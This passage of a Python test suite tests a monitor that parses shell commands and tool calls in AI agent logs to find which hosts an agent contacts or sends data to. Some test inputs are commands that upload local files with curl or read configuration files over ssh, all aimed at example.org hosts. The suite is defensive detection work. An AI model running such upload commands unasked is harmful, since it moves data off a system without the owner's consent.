    assert sorted(p for p, _ in e.reads) == ["/w/notes.txt"] and not e.writes   # the spliced path is unknown
    assert parse_shell('sh -c "$SCRIPT"', CWD).progs == {"sh"}


def test_drawing_counts_junk_definition():
    from evaluation.lineage import drawing_counts as dc
    for word in ("for", "do", "done", "in", "{", "}", "!", "case", "esac", "fi", "007"):
        assert dc.is_junk_command(word), word
    for word in ("[", "git", "For", "python3", "7z", ""):
        assert not dc.is_junk_command(word), word
    g = {"nodes": [{"id": "cmd:do", "kind": "command", "label": "do"},
                   {"id": "cmd:git", "kind": "command", "label": "git"},
                   {"id": "cmd:Key:", "kind": "command", "label": "Key:"},
                   {"id": "host:h", "kind": "host", "label": "h"},
                   {"id": "file:a", "kind": "file", "bases": ["log-field", "shell-parse"]},
                   {"id": "file:b", "kind": "file", "bases": ["shell-parse"]}],
         "edges": [{"src": "file:a", "dst": "agent:m", "basis": "log-field"},
                   {"src": "file:b", "dst": "agent:m", "basis": "shell-parse"}]}
    c = dc.count_graph(g)
    assert c["junk_ids"] == ["cmd:do"] and c["hosts"] == ["host:h"] and c["exact"] == ["file:a"]
    assert c["exact_by_edge"] == 1 and c["odd"] == {"ends_with_colon": 1}
    old = {"s": {"junk": ["cmd:do"], "hosts": ["host:h"], "exact": ["file:a"]}}
    new = {"s": {"junk": [], "hosts": ["host:h", "host:i"], "exact": ["file:a"]}}
    d = dc.compare(old, new)
    assert (d["junk_lost"], d["hosts_gained"], d["hosts_lost"], d["exact_lost"]) == (1, 1, 0, 0)


# ------------------------------------------------------------------ exits: where data leaves (mapper-exits)
# Each test is one general rule, by program and argument role or by argument shape. Hosts are example names.

def test_ssh_style_login_target_is_a_send():
    e = parse_shell('ssh -p 2222 -i key.pem deploy@box.example.org "ls /srv"', CWD)
    assert e.sends == {"box.example.org"} and not e.fetches and not e.reads
    assert parse_shell("ssh build.example.org uptime", CWD).sends == {"build.example.org"}
    assert parse_shell("sftp user@files.example.org", CWD).sends == {"files.example.org"}
    assert parse_shell("mosh --ssh='ssh -p 22' me@shell.example.org", CWD).sends == {"shell.example.org"}
    e = parse_shell("ssh $TARGET uptime", CWD)                 # unknown host: nothing is invented
    assert not e.sends and e.skipped.get("dynamic") == 1
    assert not parse_shell("ssh -V", CWD).sends


def test_git_remote_as_url_or_user_at_host():
    assert parse_shell("git push git@code.example.org:team/repo.git HEAD:main", CWD).sends == {"code.example.org"}
    assert parse_shell("git push https://code.example.org/team/repo.git main", CWD).sends == {"code.example.org"}
    e = parse_shell("git -C sub clone git@code.example.org:team/repo.git", CWD)
    assert e.fetches == {"code.example.org"} and not e.sends
    assert parse_shell("git clone https://code.example.org/a/b", CWD).fetches == {"code.example.org"}
    e = parse_shell("git remote add origin git@code.example.org:team/repo.git", CWD)   # only writes the name down
    assert not e.sends and not e.fetches
    assert not parse_shell("git log --author=me@example.org", CWD).fetches


def test_inline_program_text_names_the_hosts_it_can_contact():
    e = parse_shell("python3 -c 'import urllib.request as u; u.urlopen(\"https://api.example.org/v1\")'", CWD)
    assert e.fetches == {"api.example.org"} and not e.executed
    # docs/mapper-rules-fix-plan.md 3.2 #6: the whole-quoted-URL rule for non-Python program text had no source
    assert not parse_shell("node -e 'fetch(\"http://10.0.0.5:9200/_h\")'", CWD).fetches
    assert not parse_shell("perl -e 'print get(\"https://files.example.org/a\")'", CWD).fetches
    assert not parse_shell("python3 -m http.server 8000", CWD).fetches
    assert not parse_shell("python3 -c 'print(1)'", CWD).fetches


def test_here_document_read_by_an_interpreter_is_program_text():
    cmd = "uv run python - <<'EOF'\nimport httpx\nhttpx.get('https://api.example.org/health')\nEOF"
    e = parse_shell(cmd, CWD)
    assert e.parser == "reader" and e.fetches == {"api.example.org"}
    assert parse_shell("bash <<EOF\ncurl https://dl.example.org/x\nEOF", CWD).fetches == {"dl.example.org"}
    # the same text written to a file, or given to a program that is not an interpreter, is data
    assert not parse_shell("cat > notes.py <<'EOF'\nx = 'https://api.example.org/health'\nEOF", CWD).fetches
    assert not parse_shell("python3 run.py <<'EOF'\nhttps://api.example.org/health\nEOF", CWD).fetches


def test_argument_exits_by_shape():
    ae = agentmap.argument_exits
    # a value that is one whole URL, at any depth
    assert ae("mcp__browser__open", {"url": "https://docs.example.org/a?b=1"}, CWD)[0] == ["docs.example.org"]
    got = ae("fetch_many", {"requests": [{"url": "https://a.example.org/x"}, {"url": "http://b.example.org"}]}, CWD)
    assert got[0] == ["a.example.org", "b.example.org"]
    assert ae("tool", {"urls": ["https://a.example.org/x"]}, CWD)[0] == ["a.example.org"]
    # a URL inside prose is a mention, not an exit
    assert ae("save_issue", {"description": "see https://a.example.org/x for details"}, CWD) == ([], [], [], [])
    assert ae("tool", {"query": "example.org"}, CWD) == ([], [], [], [])
    # a terminal tool of Kavach's host tool table (a name with a source): read as shell, hosts only
    # (join 3: mapper-rules-fix used execute_command, clerk-acp run_in_terminal for the same line; both kept)
    for name in ("execute_command", "run_in_terminal"):
        got = ae(name, {"command": "curl -d @f.json https://up.example.org/in; curl https://dl.example.org/x"}, CWD)
        assert got == ([], ["up.example.org"], ["dl.example.org"], []), name
    # docs/mapper-rules-fix-plan.md 3.2 #28-37: names and keys with no source are not read as a terminal command
    assert ae("run_terminal_command", {"command": "curl https://dl.example.org/x"}, CWD) == ([], [], [], [])
    # and 3.2 #6: other program text is not read for URLs
    assert ae("js", {"code": "const r = await fetch('https://api.example.org/v2')"}, CWD)[3] == []
    assert ae("exec", {"_raw": "page.goto('https://app.example.org/login')"}, CWD)[3] == []
    assert ae("tool", "not an object", CWD) == ([], [], [], [])


def test_whole_url_argument_with_parentheses_is_read():
    # strict exits report: a whole-URL argument containing a parenthesis was not read
    ae = agentmap.argument_exits
    assert ae("mcp__x__fetch", {"url": "https://wiki.example.org/A_(b)"}, CWD)[0] == ["wiki.example.org"]
    got = ae("fetch_many", {"requests": [{"url": "https://a.example.org/p_(1)?q=(x)"}]}, CWD)
    assert got[0] == ["a.example.org"]
    # still a mention, not an exit, inside prose
    assert ae("note", {"text": "see (https://a.example.org/x) here"}, CWD) == ([], [], [], [])


def test_copilot_web_fetch_url_is_kept(tmp_path):
    # strict exits report: the web-fetch tool's URL argument was dropped by the name table
    p = _jl(tmp_path / "events.jsonl", [
        {"type": "session.start", "id": "1", "timestamp": "t0", "data": {"context": {"cwd": "/r"}}},
        {"type": "tool.execution_start", "id": "2", "timestamp": "t1",
         "data": {"toolCallId": "T1", "toolName": "web_fetch",
                  "arguments": {"url": "https://docs.example.org/guide", "max_length": 5000}}},
        {"type": "tool.execution_complete", "id": "3", "timestamp": "t2",
         "data": {"toolCallId": "T1", "success": True, "result": {"content": "ok"}}},
    ])
    assert sniff(p) == "copilot"
    _, g, _ = graph(p)
    assert ("host:docs.example.org", "agent:main", "fetched", "log-field") in edges(g)


def test_unknown_tools_draw_hosts_but_no_files(tmp_path):
    main = [
        use("t1", "mcp__browser__navigate", {"url": "https://docs.example.org/guide"}, "2026-01-01T00:00:01Z"),
        result("t1", "ok", "2026-01-01T00:00:02Z"),
        use("t2", "execute_command", {"command": "curl -o src/x.bin https://dl.example.org/x"}, "2026-01-01T00:00:03Z"),
        result("t2", "ok", "2026-01-01T00:00:04Z"),
        use("t3", "mcp__tracker__save_issue", {"description": "docs at https://wiki.example.org/p"}, "2026-01-01T00:00:05Z"),
        result("t3", "ok", "2026-01-01T00:00:06Z"),
    ]
    sess, g, stats = graph(write_session(tmp_path, main))
    hosts = {n["label"] for n in g.nodes.values() if n["kind"] == "host"}
    assert hosts == {"docs.example.org", "dl.example.org"}
    assert ("host:docs.example.org", "agent:main", "fetched", "log-field") in edges(g)
    assert ("host:dl.example.org", "agent:main", "fetched", "shell-parse") in edges(g)
    assert not [n for n in g.nodes.values() if n["kind"] == "file"]      # this step draws exits only
    call = sess.agents["main"].calls[0]
    assert call["has_raw_input"] and call["raw_input"] == {"url": "https://docs.example.org/guide"}


def test_exits_reference_uses_kavach_reading(tmp_path):
    from evaluation.lineage import exits
    r = exits.reference_exits("Bash", {"command": "curl -d @f.json https://up.example.org/in"}, CWD)
    assert r["kind"] == "execute" and r["hosts"] == {"up.example.org": "send"}
    r = exits.reference_exits("Bash", {"command": "curl https://dl.example.org/x"}, CWD)
    assert r["hosts"] == {"dl.example.org": "fetch"}
    assert exits.reference_exits("Read", {"file_path": "/w/a.txt"}, CWD)["hosts"] == {}
    main = [
        use("t1", "Bash", {"command": "curl https://dl.example.org/x"}, "2026-01-01T00:00:01Z"),
        result("t1", "ok", "2026-01-01T00:00:02Z"),
        use("t2", "Bash", {"command": "echo see https://text.example.org/page"}, "2026-01-01T00:00:03Z"),
        result("t2", "ok", "2026-01-01T00:00:04Z"),
    ]
    row, private = exits.measure_session({"name": "s1", "main": write_session(tmp_path, main)})
    c = row["counts"]
    # Kavach's reading names both hosts; the map draws only the one that is contacted
    assert row["ok"] and c["exits"] == 2 and c["exits_on_map"] == 1 and c["calls_read"] == 2
    agg = exits.aggregate([row])
    assert agg["x1_pct"] == 50.0 and agg["map_host_pairs_map_only"] == 0
    pairs = {(p["pair"], p["host"]) for p in private if "pair" in p}
    assert pairs == {("on_map", "dl.example.org"), ("reference_not_on_map", "text.example.org")}


def test_url_kept_in_a_variable_is_still_a_url():
    e = parse_shell('FE=https://app.example.org; curl -s "$FE/api/x" -o out.json', CWD)
    assert e.fetches == {"app.example.org"} and sorted(p for p, _ in e.writes) == ["/w/out.json"]
    e = parse_shell('BASE="https://up.example.org"\ncurl -X POST -d @f.json "${BASE}/in"', CWD)
    assert e.sends == {"up.example.org"}
    assert parse_shell("bash -c 'U=https://a.example.org; curl \"${U}/x\"'", CWD).fetches == {"a.example.org"}
    assert parse_shell("H=box.example.org; ssh deploy@$H uptime", CWD).sends == {"box.example.org"}
    # a value that cannot be read stays unknown, and a later unreadable value forgets the earlier one
    assert not parse_shell('X=$(pick); curl "$X/y"', CWD).fetches
    assert not parse_shell('U=https://a.example.org; U=$(pick); curl "$U/y"', CWD).fetches
    # this step reads hosts only: a file path kept in a variable is still an unknown word
    assert not parse_shell("D=/srv/data; cat $D/a.txt", CWD).reads


def test_declaring_a_variable_contacts_nothing():
    e = parse_shell("export API=https://api.example.org/v1", CWD)
    assert e.progs == {"export"} and not e.fetches and not e.sends
    e = parse_shell('export API=https://api.example.org/v1; curl "$API/items"', CWD)
    assert e.fetches == {"api.example.org"}


def test_command_run_over_ssh_is_read_for_hosts_only():
    e = parse_shell('ssh box.example.org "curl -I http://hq.example.org | head; cat /etc/app.conf"', CWD)
    assert e.sends == {"box.example.org"} and e.fetches == {"hq.example.org"}
    assert e.progs == {"ssh"} and not e.reads          # programs and files of the other machine are not drawn


def test_url_whose_host_part_is_not_written_out_names_no_host():
    e = parse_shell('FE=https://app.example.org; curl -s "$FE$REST"', CWD)
    assert not e.fetches and e.skipped.get("dynamic_host") == 1          # `app.example.org$REST` is not a host
    assert not parse_shell('curl "https://$SUB.example.org/x"', CWD).fetches
    assert parse_shell('FE=https://app.example.org; curl -s "$FE/$REST"', CWD).fetches == {"app.example.org"}
    # an unknown port or an unknown user in front does not hide the host
    assert parse_shell('curl "http://localhost:$PORT/health"', CWD).fetches == {"localhost"}
    assert parse_shell('git clone "https://$TOKEN@code.example.org/a/b.git"', CWD).fetches == {"code.example.org"}


def test_text_of_a_substitution_is_not_the_arguments_text():
    from evaluation.lineage import shellparse
    cmd = 'curl -s "$(cat <<\'EOF\'\nsee https://text.example.org/page\nEOF\n)" https://real.example.org/api'
    assert parse_shell(cmd, CWD).fetches == {"real.example.org"}
    # the inner command is still read on its own
    assert parse_shell('tool --body "$(curl -s https://inner.example.org/x)"', CWD).fetches == {"inner.example.org"}
    assert shellparse._own_text("a $(b (c) d) e `f` g") == "a   e   g"


def test_a_url_is_a_destination_only_as_a_whole_value():
    # a whole argument of a program the map has no rule for
    assert parse_shell("open https://app.example.org/#projects", CWD).fetches == {"app.example.org"}
    assert parse_shell("tool sql --endpoint=http://db.example.org:8000 --json", CWD).fetches == {"db.example.org"}
    assert parse_shell("zig fetch --save git+https://code.example.org/a/b.git", CWD).fetches == {"code.example.org"}
    # inside message text it is a mention
    assert not parse_shell('gh pr create --title t --body "Fixes https://bugs.example.org/1 and more"', CWD).fetches
    assert not parse_shell('git commit -m "docs\n\nSession: https://chat.example.org/s/1"', CWD).fetches
    assert not parse_shell('tool note --reason "tracked in https://bugs.example.org/2"', CWD).fetches
    # a search pattern or a parameter-expansion pattern is not a destination
    assert not parse_shell("rtk grep -n 'x\\|https://docs.example.org' src", CWD).fetches
    assert not parse_shell('printf "%s\\n" "${v#https://cdn.example.org/}"', CWD).fetches


def test_output_builtins_contact_nothing():
    e = parse_shell("echo https://app.example.org/x; printf '%s' https://app.example.org/y > u.txt", CWD)
    assert not e.fetches and e.progs == {"echo", "printf"} and sorted(p for p, _ in e.writes) == ["/w/u.txt"]


def test_program_text_whole_string_literal_rule():
    edit = "python3 - <<'EOF'\ns = open('README.md').read()\ns = s.replace('see https://old.example.org/a for x', 'y')\nEOF"
    assert not parse_shell(edit, CWD).fetches                       # a URL inside a longer string: a mention
    call = "python3 - <<'EOF'\nimport httpx\nr = httpx.get('https://api.example.org/health')\nEOF"
    assert parse_shell(call, CWD).fetches == {"api.example.org"}    # the whole literal: a place it can contact
    assert not parse_shell("python3 -c \"d = load(); print(d['user:https://id.example.org/v2:x'])\"", CWD).fetches
    # docs/mapper-rules-fix-plan.md 3.2 #6: only Python text is read (by Python's own parser)
    assert not parse_shell("Rscript -e 'install.packages(\"x\", repos=\"https://cran.example.org\")'", CWD).fetches
    assert agentmap.argument_exits("js", {"code": "await page.goto('http://127.0.0.1:5173/?v=1', {w: 1})"}, CWD)[3] == []
    patch = 'const p = "*** Update File: a.rs\\n+ origin: \\\"https://unit.example.org:443\\\".to_string()"; apply(p)'
    assert agentmap.argument_exits("exec", {"_raw": patch}, CWD)[3] == []      # text of a patch kept in a string


def test_url_argument_of_a_script_or_of_a_program_run_by_path():
    # docs/mapper-rules-fix-plan.md 3.2 #4: a URL handed to a script is not drawn (no manual says it is contacted)
    assert not parse_shell('python3 tools/notes.py "https://video.example.org/v/1"', CWD).fetches
    e = parse_shell('./bin/sync probe --source-url "http://127.0.0.1:5167/repo.git" --json', CWD)
    assert e.fetches == {"127.0.0.1"} and sorted(p for p, _ in e.executed) == ["/w/bin/sync"]
    # 3.2, SG28: the program word is an expansion: which program runs is not known, nothing is drawn
    assert not parse_shell('$SP/sync probe --source-url "http://127.0.0.1:5167/repo.git"', CWD).fetches


def test_command_handed_on_to_a_container_or_a_wrapper_is_read_for_hosts():
    e = parse_shell("docker exec -u root web sh -c 'wget -q -O- http://inner.example.org:8000/health'", CWD)
    assert e.fetches == {"inner.example.org"} and e.progs == {"docker"}
    assert parse_shell("docker compose -f c.yml exec -T app curl -s http://svc.example.org/ping", CWD).fetches == {
        "svc.example.org"}
    assert parse_shell("devtool shell -- curl -sS --fail https://echo.example.org/get", CWD).fetches == {"echo.example.org"}
    # docs/mapper-rules-fix-plan.md 3.2 #17: a shell among an unknown program's arguments is not read
    e = parse_shell("wrap proxy bash -lc 'curl -fsS -o /tmp/m.png http://127.0.0.1:4317/m.png; file /tmp/m.png'", CWD)
    assert not e.fetches and not e.writes and e.progs == {"wrap"}
    assert not parse_shell("npm run build -- --base=/x", CWD).fetches
    assert not parse_shell("docker ps --format '{{.Names}}'", CWD).fetches


def test_script_for_another_machine_given_as_a_here_document():
    cmd = "ssh box.example.org <<'EOF'\ncurl -fsS http://127.0.0.1:2283/api/ping\ncat /etc/app.conf\nEOF"
    e = parse_shell(cmd, CWD)
    assert e.sends == {"box.example.org"} and e.fetches == {"127.0.0.1"} and not e.reads


def test_loop_items_written_out_are_put_in():
    e = parse_shell('for u in "http://a.example.org:8731/" "http://b.example.org:8731/x"; do curl -s "$u"; done', CWD)
    assert e.fetches == {"a.example.org", "b.example.org"}
    e = parse_shell('F=one.example.org\nO=two.example.org\nfor h in $F $O; do curl -s "https://$h/v1"; done', CWD)
    assert e.fetches == {"one.example.org", "two.example.org"}
    assert parse_shell("for h in a.example.org b.example.org; do ssh deploy@$h uptime; done", CWD).sends == {
        "a.example.org", "b.example.org"}
    assert not parse_shell('for h in $(list_hosts); do curl -s "https://$h/v1"; done', CWD).fetches
    assert not parse_shell('for f in *.txt; do curl -s "https://$f/v1"; done', CWD).fetches


def test_code_cell_calls_to_unknown_tools_are_kept_for_their_arguments():
    calls = code_mode_calls('const r = await tools.web__run({open:[{ref_id:"https://docs.example.org/a"}]}); text(r)')
    assert calls and calls[0][0] == "web__run"
    assert agentmap.argument_exits("web__run", calls[0][1], CWD)[0] == ["docs.example.org"]


def test_python_program_text_is_read_from_its_own_syntax_tree():
    # a script that edits source text which holds a quoted URL: one long constant, a mention
    edit = ("python3 - <<'EOF'\nimport pathlib\np = pathlib.Path('t.go')\ns = p.read_text()\n"
            "s = s.replace('origin: \"https://unit.example.org/a.git\",', 'origin: \"x\",')\np.write_text(s)\nEOF")
    assert not parse_shell(edit, CWD).fetches
    call = "python3 - <<'EOF'\nimport urllib.request as u\nr = u.Request(\n  'https://login.example.org/v2/token',\n  data=b'')\nEOF"
    assert parse_shell(call, CWD).fetches == {"login.example.org"}
    f = "python3 -c 'import httpx; i = 3; httpx.get(f\"https://api.example.org/items/{i}\")'"
    assert parse_shell(f, CWD).fetches == {"api.example.org"}
    assert not parse_shell("python3 -c 'h = pick(); get(f\"https://{h}/x\")'", CWD).fetches     # host not written out
    assert parse_shell("python3 -c 'print get(\"https://old.example.org/a\")'", CWD).fetches == {"old.example.org"}
    cmd = "ssh box.example.org 'bash -s' <<'EOF'\ncurl -fsS http://127.0.0.1:2283/api/ping\nEOF"
    assert parse_shell(cmd, CWD).fetches == {"127.0.0.1"}


def test_exit_samples_are_seeded_stable_and_scored():
    from evaluation.lineage import exit_samples as es
    rows = []
    for i in range(60):
        rows.append({"pair": "on_map", "session": f"s{i % 12}", "agent": "main", "host": f"h{i}.example.org",
                     "in_reference": i % 3 != 0, "call": f"c{i}"})
        rows.append({"pair": "reference_not_on_map", "session": f"s{i % 12}", "agent": "main",
                     "host": f"m{i}.example.org", "call": f"d{i}"})
    rows.append({"pair": "on_map", "session": "s1", "agent": "main", "host": "(web search)", "call": "w"})
    work, final = es.draw(rows, "work", size=5), es.draw(rows, "final", size=5)
    assert es.draw(list(reversed(rows)), "final", size=5)["items"] == final["items"]      # order-independent
    assert not {i["session"] for i in work["items"]} & {i["session"] for i in final["items"]}   # disjoint halves
    assert all(i["host"] != "(web search)" for i in work["items"] + final["items"])
    # an item that is still there after a change keeps its place; a new one enters by the same rule
    fewer = [r for r in rows if r["host"] != final["items"][0]["host"]]
    again = es.draw(fewer, "final", size=5)
    assert [i["id"] for i in again["items"] if i["population"] == "on_map"][:4] == \
        [i["id"] for i in final["items"] if i["population"] == "on_map"][1:5]
    a = {i["id"]: ("exit" if i["population"] == "on_map" else "not_exit") for i in final["items"]}
    one = es.score(final, a)
    assert one["s1"]["pct"] == 100.0 and one["s2"]["pct"] == 100.0 and one["labellings"] == 1
    b = dict(a)
    first = final["items"][0]["id"]
    b[first] = "not_exit"
    two = es.score(final, a, b)
    assert two["agreement"]["same"] == len(final["items"]) - 1
    assert two["labels"]["on_map"]["cannot_tell"] == 1            # a disagreement is counted as cannot tell
    assert es.wilson(0, 0) == (None, None) and es.wilson(10, 10)[1] == 1.0
